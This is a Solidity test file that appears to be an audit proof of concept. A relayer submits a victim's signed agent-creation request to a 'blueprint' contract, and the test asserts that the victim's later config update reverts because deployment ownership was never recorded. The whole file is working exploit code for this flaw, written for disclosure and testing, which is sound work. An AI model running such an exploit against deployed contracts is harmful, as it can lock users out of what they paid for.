// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_293_L09_r1 is ExhibitHarness {
    address signer;
    address relayer;
    bytes32 pid;
    string proposal = "proposal";
    string url = "https://example.com";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        signer = vm.addr(0xA11CE);
        relayer = address(0xBEEF);
        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        _setupPayment();
        pid = keccak256("proj1");
        bytes32 requestID = _createWithSig();
        _assertUpdateReverts(requestID);
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createWithSig() private returns (bytes32) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(relayer);
        return blueprint.createAgentWithTokenWithSig(pid, proposal, workerAddress, url, address(mockToken), sig);
    }

    function _assertUpdateReverts(bytes32 requestID) private {
        vm.prank(signer);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                address(mockToken), pid, requestID, "updated"
            )
        );
        assertFalse(ok, "update should revert if deploymentOwners not set");
    }
}
